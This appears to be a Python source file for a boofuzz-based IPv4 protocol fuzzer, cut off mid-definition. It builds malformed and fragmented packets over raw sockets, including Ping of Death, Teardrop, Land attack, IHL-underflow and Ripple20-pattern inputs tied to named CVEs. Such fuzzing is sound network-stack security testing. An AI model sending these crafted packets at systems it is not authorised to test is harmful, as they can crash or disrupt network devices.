"""IPv4 Protocol Fuzzer

Optimized test ordering for maximum early coverage and crash detection:
- Phase 1: Quick feature sweep (all packet types once) ~30 sec
- Phase 2: High-crash tests (fragment exploits, option exploits) ~3 min
- Phase 3: CVE-targeted operations (known vulnerabilities) ~3 min
- Phase 4: Boundary attacks and validation tests ~2 min
- Phase 5: Standard packet types and remaining tests

CVE Coverage:
- CVE-1999-0128 (Ping of Death)
- CVE-1999-0015 (Teardrop)
- CVE-2019-12256 (IPnet option parsing)
- CVE-2020-11896 (Ripple20 - Treck TCP/IP)
- CVE-2020-11900 (Ripple20 - double free)
- CVE-2020-11909 (Ripple20 - improper validation)
"""

import struct
from typing import List

from boofuzz import Block, Byte, Checksum, DWord, Group, Request, Size, Static, Word

from oida.fuzz.core.base_fuzzer import BaseFuzzer, RequestInfo
from oida.fuzz.core.config import FuzzerConfig, ProtocolType
from oida.fuzz.primitives.dynamic import SmartBytes, SmartString


class IPv4Fuzzer(BaseFuzzer):
    """IPv4 Protocol Fuzzer for IP layer security testing

    Test ordering is optimized for breadth-first coverage with high-crash
    tests prioritized early. Critical CVEs are tested within first 3 minutes.
    """

    # Raw L2 has no meaningful socket/ping oracle; monitors are opt-in via -M.
    # Must be "none": a default TCP socket monitor against a portless raw-L2
    # target fails every liveness check -> false "target down" / restart churn.
    DEFAULT_MONITORS = "none"

    PROTOCOL_OPTIONS = {
        "ttl": {"type": int, "default": 64, "description": "Time to Live", "example": "128"},
        "protocol": {
            "type": int,
            "default": 6,
            "description": "IP protocol number (6=TCP, 17=UDP, 1=ICMP)",
            "choices": [1, 6, 17, 41, 47, 50, 51, 58, 89, 132],
            "example": "17",
        },
        "source_ip": {
            "type": str,
            "default": "192.168.1.100",
            "description": "Source IP address",
            "example": "10.0.0.1",
        },
        "dest_ip": {
            "type": str,
            "default": None,
            "description": "Destination IP address (default: target IP)",
            "example": "10.0.0.2",
        },
        "source_mac": {
            "type": str,
            "default": "00:11:22:33:44:55",
            "description": "Source MAC address",
            "example": "aa:bb:cc:dd:ee:ff",
        },
        "dest_mac": {
            "type": str,
            "default": "ff:ff:ff:ff:ff:ff",
            "description": "Destination MAC address",
            "example": "00:00:00:00:00:01",
        },
        "include_ethernet": {
            "type": bool,
            "default": True,
            "description": "Send full Ethernet frames over AF_PACKET (needs -O interface). "
            "false sends bare IP over IP_HDRINCL, where the kernel rewrites Total "
            "Length and Checksum and rejects IHL < 5",
            "example": "false",
        },
        "include_options": {
            "type": bool,
            "default": False,
            "description": "Include IP options",
            "example": "true",
        },
        "fragment": {
            "type": bool,
            "default": False,
            "description": "Enable fragmentation fuzzing",
            "example": "true",
        },
        "tos": {
            "type": int,
            "default": 0,
            "description": "Type of Service / DSCP byte",
            "example": "184",
        },
        "identification": {
            "type": int,
            "default": 1,
            "description": "IP identification field",
            "example": "12345",
        },
        "vlan_id": {
            "type": int,
            "default": None,
            "description": "VLAN ID for 802.1Q tagging",
            "example": "100",
        },
    }

    @classmethod
    def get_request_definitions(cls) -> List[RequestInfo]:
        """Get static request definitions for --list-requests"""
        return [
            # Phase 1: Quick Coverage
            RequestInfo(
                "IPv4_Quick_Coverage", "Quick sweep: all packet types once (~30 sec)", "baseline"
            ),
            # Phase 2: High-crash CVE exploits (prioritized early)
            RequestInfo(
                "IPv4_Fragment_Exploits",
                "Fragment attacks: Ping of Death and reassembly edge cases (CVE-1999-0128)",
                "exploit",
            ),
            RequestInfo(
                "IPv4_Teardrop_First",
                "Teardrop attack (CVE-1999-0015): first fragment, bytes [0, 40)",
                "exploit",
            ),
            RequestInfo(
                "IPv4_Teardrop_Overlap",
                "Teardrop attack (CVE-1999-0015): overlapping fragment, chained after "
                "IPv4_Teardrop_First",
                "exploit",
            ),
            RequestInfo(
                "IPv4_Option_Exploits", "Option parsing attacks (CVE-2019-12256 pattern)", "exploit"
            ),
            RequestInfo(
                "IPv4_Integer_Exploits", "Integer overflow and underflow attacks", "exploit"
            ),
            RequestInfo(
                "IPv4_Ripple20_Attacks",
                "Treck TCP/IP CVE attacks (CVE-2020-11896/11900/11909)",
                "exploit",
            ),
            # Phase 3: Boundary and validation tests
            RequestInfo(
                "IPv4_State_Attacks",
                "State confusion: Land attack, broadcast, loopback",
                "boundary",
            ),
            RequestInfo("IPv4_Corrupted_Checksum", "Checksum validation bypass tests", "boundary"),
            RequestInfo("IPv4_Incorrect_Length", "Length field validation attacks", "boundary"),
            RequestInfo("IPv4_Malformed", "Malformed packet structure tests", "boundary"),
            RequestInfo(
                "IPv4_IHL_Underflow",
                "IHL field < 5 (header length below 20-byte minimum)",
                "boundary",
            ),
            RequestInfo(
                "IPv4_Fragment_MF_Misaligned",
                "MF=1 fragment with non-8-byte-aligned offset and length (reassembly bug)",
                "exploit",
            ),
            RequestInfo(
                "IPv4_Lone_Tail_Fragment",
                "Lone tail fragment: MF=0, large non-zero offset, no head (missing-head reassembly)",
                "exploit",
            ),
            # Phase 4: Standard packet types
            RequestInfo("IPv4_Basic", "Basic IPv4 packet fuzzing", "protocol"),
            RequestInfo("IPv4_TCP", "IPv4 with TCP payload", "protocol"),
            RequestInfo("IPv4_UDP", "IPv4 with UDP payload", "protocol"),
            RequestInfo("IPv4_ICMP", "IPv4 with ICMP payload", "protocol"),
            # Phase 5: Optional extended tests
            RequestInfo(
                "IPv4_With_Options",
                "IPv4 with IP options (requires --option include_options=true)",
                "extended",
            ),
            RequestInfo(
                "IPv4_Fragment_First",
                "First fragment test (requires --option fragment=true)",
                "extended",
            ),
            RequestInfo(
                "IPv4_Fragment_Middle",
                "Middle fragment test (requires --option fragment=true)",
                "extended",
            ),
            RequestInfo(
                "IPv4_Fragment_Last",
                "Last fragment test (requires --option fragment=true)",
                "extended",
            ),
        ]

    def __init__(self, config: FuzzerConfig, connection_factory=None):
        # Default: every request is a full L2 frame on AF_PACKET (needs -O
        # interface), so the IP header reaches the wire byte for byte. Without
        # the Ethernet header it is a bare IP packet on an IP_HDRINCL socket,
        # where Linux rewrites Total Length and Checksum and rejects IHL < 5.
        include_ethernet = config.get_option("include_ethernet", True)
        config.protocol_type = ProtocolType.RAW_L2 if include_ethernet else ProtocolType.RAW
        super().__init__(config, connection_factory)

    def _ip_to_bytes(self, ip_string):
        """Convert IP address string to bytes"""
        parts = ip_string.split(".")
        return bytes([int(p) for p in parts])

    def _mac_to_bytes(self, mac_string):
        """Convert MAC address string to bytes"""
        parts = mac_string.replace(":", "").replace("-", "")
        return bytes.fromhex(parts)

    def _ip_checksum(self, data):
        """Internet checksum (RFC 791 ž3.1/RFC 1071): ones'-complement sum of
        16-bit words, folded, then ones'-complemented."""
        if len(data) % 2:
            data += b"\x00"
        total = sum(struct.unpack(f">{len(data) // 2}H", data))
        total = (total & 0xFFFF) + (total >> 16)
        total = (total & 0xFFFF) + (total >> 16)
        return (~total) & 0xFFFF

    def _with_ip_checksum(self, packet):
        """Patch a hand-packed exploit packet's IP header checksum field so a
        real stack's checksum validator passes it through to option/fragment/
        protocol processing instead of dropping it at ip_rcv. Packets whose
        IHL claims more bytes than the buffer holds, or whose version is not
        4, are testing a check that runs before the checksum and are left
        untouched (checksum 0, as before)."""
        version_ihl = packet[0]
        ihl = (version_ihl & 0x0F) * 4
        if (version_ihl >> 4) != 4 or ihl < 20 or ihl > len(packet):
            return packet
        header = bytearray(packet[:ihl])
        header[10:12] = b"\x00\x00"
        header[10:12] = struct.pack(">H", self._ip_checksum(bytes(header)))
        return bytes(header) + packet[ihl:]

    def _with_tcp_checksum(self, packet, source_ip, dest_ip):
        """Patch the TCP segment's checksum following the IP header. Unlike
        UDP, 0 is never a legal TCP checksum, so an unpatched segment is
        dropped by tcp_v4_rcv before it exercises anything."""
        ihl = (packet[0] & 0x0F) * 4
        segment = bytearray(packet[ihl:])
        segment[16:18] = b"\x00\x00"
        pseudo_header = (
            self._ip_to_bytes(source_ip)
            + self._ip_to_bytes(dest_ip)
            + struct.pack(">BBH", 0, 6, len(segment))
        )
        segment[16:18] = struct.pack(">H", self._ip_checksum(pseudo_header + bytes(segment)))
        return packet[:ihl] + bytes(segment)

    def _with_icmp_checksum(self, packet):
        """Patch the ICMP message checksum following the IP header (covers
        the whole ICMP message, no pseudo-header, unlike TCP/UDP)."""
        ihl = (packet[0] & 0x0F) * 4
        message = bytearray(packet[ihl:])
        message[2:4] = b"\x00\x00"
        message[2:4] = struct.pack(">H", self._ip_checksum(bytes(message)))
        return packet[:ihl] + bytes(message)

    @staticmethod
    def _all_values(values):
        """Duplicate a Group's first value so every listed value is sent.

        boofuzz's Group.__init__ pops values[0] into default_value and
        removes it from the value list; mutations() (and therefore every
        test case) comes only from what remains, so the first entry is
        silently never sent. Prepending a copy makes that copy absorb the
        default-value slot while the original stays in values, restoring
        one test case per listed value, including the first.
        """
        return [values[0]] + list(values) if values else values

    def _create_ip_header_bytes(
        self,
        version_ihl,
        tos,
        total_length,
        identification,
        flags_frag,
        ttl,
        protocol,
        source_ip,
        dest_ip,
    ):
        """Create raw IP header bytes for exploit payloads"""
        return struct.pack(
            ">BBHHHBBH4s4s",
            version_ihl,
            tos,
            total_length,
            identification,
            flags_frag,
            ttl,
            protocol,
            0,
            self._ip_to_bytes(source_ip),
            self._ip_to_bytes(dest_ip),
        )

    def _define_protocol(self):
        """Define IPv4 protocol structure.

        Test ordering is optimized for maximum early coverage and crash detection:
        - Phase 1: Quick feature sweep (all packet types once) ~30 sec
        - Phase 2: High-crash tests (CVE fragment/option exploits) ~3 min
        - Phase 3: Ripple20 CVE attacks and state confusion ~2 min
        - Phase 4: Boundary attacks (checksum, length validation) ~2 min
        - Phase 5: Standard packet types and extended tests
        """
        # Get protocol options
        ttl = self.config.get_option("ttl", 64)
        protocol = self.config.get_option("protocol", 6)  # TCP by default
        source_ip = self.config.get_option("source_ip", "192.168.1.100")
        dest_ip = self.config.get_option("dest_ip", self.config.target_ip)
        source_mac = self.config.get_option("source_mac", "00:11:22:33:44:55")
        dest_mac = self.config.get_option("dest_mac", "ff:ff:ff:ff:ff:ff")
        include_ethernet = self.config.get_option("include_ethernet", True)
        include_options = self.config.get_option("include_options", False)
        fragment = self.config.get_option("fragment", False)
        tos = self.config.get_option("tos", 0)
        identification = self.config.get_option("identification", 1)
        vlan_id = self.config.get_option("vlan_id", None)

        def eth(fuzzable=False):
            """Ethernet II header for -O include_ethernet=true, else nothing.

            Every request must carry it in that mode: the buffer then goes out
            over AF_PACKET (RAW_L2) as a complete frame, and a bare IP packet
            there would put its first 14 bytes in the MAC/EtherType fields.
            """
            if not include_ethernet:
                return Static("Ethernet_Absent", "")
            vlan = (
                Block(
                    "VLAN_Tag",
                    children=(
                        Word("TPID", 0x8100, endian=">", fuzzable=False),  # 802.1Q
                        Word(
                            "TCI", (vlan_id & 0x0FFF) | 0x2000, endian=">", fuzzable=fuzzable
                        ),  # PCP=0, DEI=0, VID
                    ),
                )
                if vlan_id is not None
                else Static("VLAN_Absent", "")
            )
            return Block(
                "Ethernet_Header",
                children=(
                    SmartBytes("Dest_MAC", self._mac_to_bytes(dest_mac), size=6, fuzzable=fuzzable),
                    SmartBytes(
                        "Source_MAC", self._mac_to_bytes(source_mac), size=6, fuzzable=fuzzable
                    ),
                    vlan,
                    Word("EtherType", 0x0800, endian=">", fuzzable=fuzzable),  # IPv4
                ),
            )

        def tcp_checksum_algorithm(data):
            """boofuzz Checksum algorithm callback for a recursive TCP checksum.

            boofuzz ships no 'tcp' algorithm (its 'udp' one hardcodes protocol
            17 in the pseudo-header), so TCP_Header's Checksum primitive calls
            this instead. `data` is TCP_Header rendered with its own checksum
            field zeroed; source_ip/dest_ip match the Block's own IP_Header
            defaults, same as the rest of this module's static TCP checksums.
            """
            pseudo_header = (
                self._ip_to_bytes(source_ip)
                + self._ip_to_bytes(dest_ip)
                + struct.pack(">BBH", 0, 6, len(data))
            )
            return struct.pack(">H", self._ip_checksum(pseudo_header + data))

        # ==================== PHASE 1: QUICK COVERAGE (~30 sec) ====================
        # Touch all packet types once with minimal params for maximum breadth coverage
        # This ensures all major code paths are exercised within first 30 seconds
        ipv4_quick_coverage = Request(
            "IPv4_Quick_Coverage",
            children=(
                eth(),
                Group(
                    "packet_types",
                    # Every value gets a real IP header checksum (see
                    # _with_ip_checksum): a stack drops a bad one at ip_rcv
                    # before any of these code paths run. TCP/ICMP also get a
                    # real transport checksum (0 is legal only for UDP).
                    values=self._all_values(
                        [
                            self._with_ip_checksum(p)
                            for p in [
                                # Basic IPv4 (protocol 6 = TCP)
                                self._with_tcp_checksum(
                                    self._create_ip_header_bytes(
                                        0x45, 0, 40, 1, 0x4000, 64, 6, source_ip, dest_ip
                                    )
                                    + struct.pack(
                                        ">HHIIBBHHH", 12345, 80, 1, 0, 0x50, 0x02, 8192, 0, 0
                                    ),
                                    source_ip,
                                    dest_ip,
                                ),
                                # UDP packet (protocol 17)
                                self._create_ip_header_bytes(
                                    0x45, 0, 28, 2, 0x4000, 64, 17, source_ip, dest_ip
                                )
                                + struct.pack(">HHHH", 54321, 53, 8, 0),
                                # ICMP Echo Request (protocol 1)
                                self._with_icmp_checksum(
                                    self._create_ip_header_bytes(
                                        0x45, 0, 28, 3, 0x4000, 64, 1, source_ip, dest_ip
                                    )
                                    + struct.pack(">BBHHH", 8, 0, 0, 1, 1)
                                ),
                                # IPv4 with options (IHL=6)
                                self._create_ip_header_bytes(
                                    0x46, 0, 24, 4, 0x4000, 64, 6, source_ip, dest_ip
                                )
                                + b"\x01\x07\x03\x04",  # NOP + Record Route
                                # Fragment (MF=1, offset=0)
                                self._create_ip_header_bytes(
                                    0x45, 0, 28, 5, 0x2000, 64, 17, source_ip, dest_ip
                                )
                                + b"FRAGMENT",
                                # Malformed (invalid version=0)
                                self._create_ip_header_bytes(
                                    0x05, 0xFF, 20, 6, 0xFFFF, 0, 255, "0.0.0.0", "255.255.255.255"
                                ),
                                # TOS/DSCP variations
                                self._with_tcp_checksum(
                                    self._create_ip_header_bytes(
                                        0x45, 0xB8, 40, 7, 0x4000, 64, 6, source_ip, dest_ip
                                    )
                                    + struct.pack(
                                        ">HHIIBBHHH", 12345, 80, 1, 0, 0x50, 0x02, 8192, 0, 0
                                    ),
                                    source_ip,
                                    dest_ip,
                                ),
                                # GRE encapsulation (protocol 47)
                                self._create_ip_header_bytes(
                                    0x45, 0, 28, 8, 0x4000, 64, 47, source_ip, dest_ip
                                )
                                + struct.pack(">HH", 0, 0x0800),  # GRE header
                                # ESP (protocol 50) - IPsec
                                self._create_ip_header_bytes(
                                    0x45, 0, 36, 9, 0x4000, 64, 50, source_ip, dest_ip
                                )
                                + struct.pack(">II", 0x12345678, 1),  # SPI + Sequence
                                # AH (protocol 51) - IPsec
                                self._create_ip_header_bytes(
                                    0x45, 0, 32, 10, 0x4000, 64, 51, source_ip, dest_ip
                                )
                                + struct.pack(">BBHII", 6, 4, 0, 0x12345678, 1),
                            ]
                        ]
                    ),
                ),
            ),
        )

        # Basic IPv4 packet with optional Ethernet header
        ipv4_basic = Request(
            "IPv4_Basic",
            children=(
                eth(fuzzable=True),
                Block(
                    "IP_Header",
                    children=(
                        # Version (4) and IHL (5 for 20 bytes)
                        Byte("Version_IHL", 0x45, fuzzable=True),
                        # Type of Service / DSCP + ECN
                        Byte("TOS", tos, fuzzable=True),
                        # Total Length (dynamically calculated: IP header + payload)
                        # offset=20 already accounts for the 20-byte header, so
                        # inclusive must stay False: inclusive=True would add
                        # the Size field's own 2 bytes a second time, inflating
                        # Total_Length by 2 over the real packet length.
                        Size(
                            "Total_Length",
                            block_name="Payload",
                            length=2,
                            endian=">",
                            inclusive=False,
                            offset=20,
                            fuzzable=False,
                        ),
                        # Identification
                        Word("Identification", identification, endian=">", fuzzable=True),
                        # Flags and Fragment Offset
                        Word(
                            "Flags_FragOffset", 0x4000, endian=">", fuzzable=True
                        ),  # Don't Fragment
                        # Time to Live
                        Byte("TTL", ttl, fuzzable=True),
                        # Protocol
                        Byte("Protocol", protocol, fuzzable=True),
                        # Header Checksum (calculated by boofuzz)
                        Checksum(
                            "Checksum",
                            block_name="IP_Header",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        # Source IP Address
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=True
                        ),
                        # Destination IP Address
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=True),
                    ),
                ),
                # Payload (varies by protocol)
                Block(
                    "Payload",
                    children=(
                        SmartString("Data", "ipv4-payload-data", max_len=1480, fuzzable=True),
                    ),
                ),
            ),
        )

        # IPv4 with options
        if include_options:
            ipv4_with_options = Request(
                "IPv4_With_Options",
                children=(
                    eth(),
                    Block(
                        "IP_Header",
                        children=(
                            # Version (4) and IHL (7: 20-byte base + 8 option
                            # bytes below, so Options ends exactly at the
                            # header boundary with no spill into Payload)
                            Byte("Version_IHL", 0x47, fuzzable=True),
                            Byte("TOS", tos, fuzzable=True),
                            # 28-byte header + 20-byte "ipv4-options-payload"
                            Word("Total_Length", 48, endian=">", fuzzable=True),
                            Word("Identification", identification + 1, endian=">", fuzzable=True),
                            Word("Flags_FragOffset", 0x4000, endian=">", fuzzable=True),
                            Byte("TTL", ttl, fuzzable=True),
                            Byte("Protocol", protocol, fuzzable=True),
                            Checksum(
                                "Checksum",
                                block_name="IP_Header",
                                algorithm="ipv4",
                                length=2,
                                endian=">",
                                fuzzable=False,
                            ),
                            SmartBytes(
                                "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=True
                            ),
                            SmartBytes(
                                "Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=True
                            ),
                            # IP Options: Record Route (RFC 791 3.1) sized for
                            # one recorded-hop slot (length = 3 + 4*1 = 7) so
                            # RR_Pointer=4 (the first data byte, 1-indexed) is
                            # a valid, non-overflowing pointer; EOL then lands
                            # on the last header byte instead of in Payload.
                            Block(
                                "Options",
                                children=(
                                    Byte("RR_Type", 7, fuzzable=True),
                                    Byte("RR_Length", 7, fuzzable=True),
                                    Byte("RR_Pointer", 4, fuzzable=True),
                                    SmartBytes(
                                        "RR_Data", b"\x00\x00\x00\x00", size=4, fuzzable=True
                                    ),
                                    # End of Options
                                    Byte("EOL", 0, fuzzable=True),
                                ),
                            ),
                        ),
                    ),
                    Block(
                        "Payload",
                        children=(
                            SmartString(
                                "Data", "ipv4-options-payload", max_len=1476, fuzzable=True
                            ),
                        ),
                    ),
                ),
            )

        # Fragmented IPv4 packets
        if fragment:
            # First fragment
            ipv4_fragment_1 = Request(
                "IPv4_Fragment_First",
                children=(
                    eth(),
                    Block(
                        "IP_Header",
                        children=(
                            Byte("Version_IHL", 0x45, fuzzable=True),
                            Byte("TOS", tos, fuzzable=True),
                            Word("Total_Length", 28, endian=">", fuzzable=True),
                            Word("Identification", identification + 100, endian=">", fuzzable=True),
                            # More Fragments flag set, offset 0
                            Word("Flags_FragOffset", 0x2000, endian=">", fuzzable=True),
                            Byte("TTL", ttl, fuzzable=True),
                            Byte("Protocol", protocol, fuzzable=True),
                            Checksum(
                                "Checksum",
                                block_name="IP_Header",
                                algorithm="ipv4",
                                length=2,
                                endian=">",
                                fuzzable=False,
                            ),
                            SmartBytes(
                                "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=True
                            ),
                            SmartBytes(
                                "Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=True
                            ),
                        ),
                    ),
                    # First 8 bytes of data
                    Block(
                        "Fragment_Data",
                        children=(SmartBytes("Data", b"FRAGMENT1", size=8, fuzzable=True),),
                    ),
                ),
            )

            # Middle fragment
            ipv4_fragment_2 = Request(
                "IPv4_Fragment_Middle",
                children=(
                    eth(),
                    Block(
                        "IP_Header",
                        children=(
                            Byte("Version_IHL", 0x45, fuzzable=True),
                            Byte("TOS", tos, fuzzable=True),
                            Word("Total_Length", 28, endian=">", fuzzable=True),
                            Word("Identification", identification + 100, endian=">", fuzzable=True),
                            # More Fragments flag set, offset 8
                            Word("Flags_FragOffset", 0x2001, endian=">", fuzzable=True),
                            Byte("TTL", ttl, fuzzable=True),
                            Byte("Protocol", protocol, fuzzable=True),
                            Checksum(
                                "Checksum",
                                block_name="IP_Header",
                                algorithm="ipv4",
                                length=2,
                                endian=">",
                                fuzzable=False,
                            ),
                            SmartBytes(
                                "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=True
                            ),
                            SmartBytes(
                                "Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=True
                            ),
                        ),
                    ),
                    Block(
                        "Fragment_Data",
                        children=(SmartBytes("Data", b"FRAGMENT2", size=8, fuzzable=True),),
                    ),
                ),
            )

            # Last fragment
            ipv4_fragment_3 = Request(
                "IPv4_Fragment_Last",
                children=(
                    eth(),
                    Block(
                        "IP_Header",
                        children=(
                            Byte("Version_IHL", 0x45, fuzzable=True),
                            Byte("TOS", tos, fuzzable=True),
                            Word("Total_Length", 28, endian=">", fuzzable=True),
                            Word("Identification", identification + 100, endian=">", fuzzable=True),
                            # No More Fragments, offset 16
                            Word("Flags_FragOffset", 0x0002, endian=">", fuzzable=True),
                            Byte("TTL", ttl, fuzzable=True),
                            Byte("Protocol", protocol, fuzzable=True),
                            Checksum(
                                "Checksum",
                                block_name="IP_Header",
                                algorithm="ipv4",
                                length=2,
                                endian=">",
                                fuzzable=False,
                            ),
                            SmartBytes(
                                "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=True
                            ),
                            SmartBytes(
                                "Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=True
                            ),
                        ),
                    ),
                    Block(
                        "Fragment_Data",
                        children=(SmartBytes("Data", b"FRAGMENT3", size=8, fuzzable=True),),
                    ),
                ),
            )

        # IPv4 with various protocols
        # TCP payload
        ipv4_tcp = Request(
            "IPv4_TCP",
            children=(
                eth(),
                Block(
                    "IP_Header",
                    children=(
                        Byte("Version_IHL", 0x45, fuzzable=True),
                        Byte("TOS", tos, fuzzable=True),
                        Word("Total_Length", 40, endian=">", fuzzable=True),
                        Word("Identification", identification + 200, endian=">", fuzzable=True),
                        Word("Flags_FragOffset", 0x4000, endian=">", fuzzable=True),
                        Byte("TTL", ttl, fuzzable=True),
                        Byte("Protocol", 6, fuzzable=False),  # TCP
                        Checksum(
                            "Checksum",
                            block_name="IP_Header",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=True
                        ),
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=True),
                    ),
                ),
                Block(
                    "TCP_Header",
                    children=(
                        Word("Source_Port", 12345, endian=">", fuzzable=True),
                        Word("Dest_Port", 80, endian=">", fuzzable=True),
                        DWord("Sequence", 1, endian=">", fuzzable=True),
                        DWord("Acknowledgment", 0, endian=">", fuzzable=True),
                        Byte("Data_Offset_Flags", 0x50, fuzzable=True),  # 5 * 4 = 20 bytes
                        Byte("Flags", 0x02, fuzzable=True),  # SYN
                        Word("Window", 8192, endian=">", fuzzable=True),
                        # A real checksum: TCP_Checksum=0 is never legal and is
                        # dropped by tcp_v4_rcv before anything past it is parsed.
                        Checksum(
                            "TCP_Checksum",
                            block_name="TCP_Header",
                            algorithm=tcp_checksum_algorithm,
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        Word("Urgent", 0, endian=">", fuzzable=True),
                    ),
                ),
            ),
        )

        # UDP payload
        ipv4_udp = Request(
            "IPv4_UDP",
            children=(
                eth(),
                Block(
                    "IP_Header",
                    children=(
                        Byte("Version_IHL", 0x45, fuzzable=True),
                        Byte("TOS", tos, fuzzable=True),
                        Word("Total_Length", 28, endian=">", fuzzable=True),
                        Word("Identification", identification + 300, endian=">", fuzzable=True),
                        Word("Flags_FragOffset", 0x4000, endian=">", fuzzable=True),
                        Byte("TTL", ttl, fuzzable=True),
                        Byte("Protocol", 17, fuzzable=False),  # UDP
                        Checksum(
                            "Checksum",
                            block_name="IP_Header",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=True
                        ),
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=True),
                    ),
                ),
                Block(
                    "UDP_Header",
                    children=(
                        Word("Source_Port", 54321, endian=">", fuzzable=True),
                        Word("Dest_Port", 53, endian=">", fuzzable=True),
                        Word("Length", 8, endian=">", fuzzable=True),
                        Word("UDP_Checksum", 0, endian=">", fuzzable=True),
                    ),
                ),
            ),
        )

        # ICMP payload
        ipv4_icmp = Request(
            "IPv4_ICMP",
            children=(
                eth(),
                Block(
                    "IP_Header",
                    children=(
                        Byte("Version_IHL", 0x45, fuzzable=True),
                        Byte("TOS", tos, fuzzable=True),
                        Word("Total_Length", 28, endian=">", fuzzable=True),
                        Word("Identification", identification + 400, endian=">", fuzzable=True),
                        Word("Flags_FragOffset", 0x4000, endian=">", fuzzable=True),
                        Byte("TTL", ttl, fuzzable=True),
                        Byte("Protocol", 1, fuzzable=False),  # ICMP
                        Checksum(
                            "Checksum",
                            block_name="IP_Header",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=True
                        ),
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=True),
                    ),
                ),
                Block(
                    "ICMP_Header",
                    children=(
                        Byte("Type", 8, fuzzable=True),  # Echo Request
                        Byte("Code", 0, fuzzable=True),
                        # A real checksum: ICMP_Checksum=0 is invalid for a
                        # non-empty message and is dropped by icmp_rcv.
                        Checksum(
                            "ICMP_Checksum",
                            block_name="ICMP_Header",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        Word("Identifier", 1, endian=">", fuzzable=True),
                        Word("Sequence", 1, endian=">", fuzzable=True),
                    ),
                ),
            ),
        )

        # Malformed packets
        ipv4_malformed = Request(
            "IPv4_Malformed",
            children=(
                eth(),
                Block(
                    "IP_Header",
                    children=(
                        # Invalid version
                        Byte("Version_IHL", 0x05, fuzzable=True),  # Version 0, IHL 5
                        Byte("TOS", 0xFF, fuzzable=True),
                        Word("Total_Length", 10, endian=">", fuzzable=True),  # Too small
                        Word("Identification", 0xFFFF, endian=">", fuzzable=True),
                        Word("Flags_FragOffset", 0xFFFF, endian=">", fuzzable=True),
                        Byte("TTL", 0, fuzzable=True),  # Zero TTL
                        Byte("Protocol", 255, fuzzable=True),  # Reserved protocol
                        Word(
                            "Checksum", 0xFFFF, endian=">", fuzzable=True
                        ),  # Intentionally bad checksum
                        SmartBytes("Source_IP", b"\x00\x00\x00\x00", size=4, fuzzable=True),
                        SmartBytes("Dest_IP", b"\xff\xff\xff\xff", size=4, fuzzable=True),
                    ),
                ),
            ),
        )

        # IHL Underflow - IHL field lies below the 20-byte (IHL=5) minimum.
        # The version/IHL byte is mutated through a Group (0x40..0x44 => IHL 0..4)
        # while the rest stays a valid IPv4 packet so the parser reaches the IHL check.
        ipv4_ihl_underflow = Request(
            "IPv4_IHL_Underflow",
            children=(
                eth(),
                Block(
                    "IP_Header",
                    children=(
                        # Version=4, IHL=0..4 (all below the legal minimum of 5)
                        Group(
                            "Bad_Version_IHL",
                            values=self._all_values(
                                [
                                    b"\x40",  # IHL=0
                                    b"\x41",  # IHL=1
                                    b"\x42",  # IHL=2
                                    b"\x43",  # IHL=3
                                    b"\x44",  # IHL=4
                                ]
                            ),
                        ),
                        Byte("TOS", tos, fuzzable=False),
                        Word("Total_Length", 40, endian=">", fuzzable=False),
                        Word("Identification", identification + 700, endian=">", fuzzable=False),
                        Word("Flags_FragOffset", 0x4000, endian=">", fuzzable=False),
                        Byte("TTL", ttl, fuzzable=False),
                        Byte("Protocol", protocol, fuzzable=False),
                        Checksum(
                            "Checksum",
                            block_name="IP_Header",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=False
                        ),
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=False),
                    ),
                ),
                Block(
                    "Payload",
                    children=(
                        SmartString("Data", "ihl-underflow-test", max_len=100, fuzzable=False),
                    ),
                ),
            ),
        )

        # Fragment with MF=1 whose payload length is NOT a multiple of 8, at a
        # fragment offset that is not 8-byte aligned. Non-final fragments are
        # required to be 8-byte aligned; this targets reassembly length-assumption bugs.
        ipv4_fragment_mf_misaligned = Request(
            "IPv4_Fragment_MF_Misaligned",
            children=(
                eth(),
                Block(
                    "IP_Header",
                    children=(
                        Byte("Version_IHL", 0x45, fuzzable=False),
                        Byte("TOS", tos, fuzzable=False),
                        # 20-byte header + 13-byte payload = 33 (not a multiple of 8)
                        Word("Total_Length", 33, endian=">", fuzzable=False),
                        Word("Identification", identification + 710, endian=">", fuzzable=False),
                        # MF=1 (0x2000) with fragment offset 3 (byte 24, not 8-byte aligned)
                        Word("Flags_FragOffset", 0x2003, endian=">", fuzzable=False),
                        Byte("TTL", ttl, fuzzable=False),
                        Byte("Protocol", protocol, fuzzable=False),
                        Checksum(
                            "Checksum",
                            block_name="IP_Header",
                            algorithm="ipv4",
                            length=2,
                            endian=">",
                            fuzzable=False,
                        ),
                        SmartBytes(
                            "Source_IP", self._ip_to_bytes(source_ip), size=4, fuzzable=False
                        ),
                        SmartBytes("Dest_IP", self._ip_to_bytes(dest_ip), size=4, fuzzable=False),
                    ),
                ),
                # 13-byte payload (not a multiple of 8)
                Block(
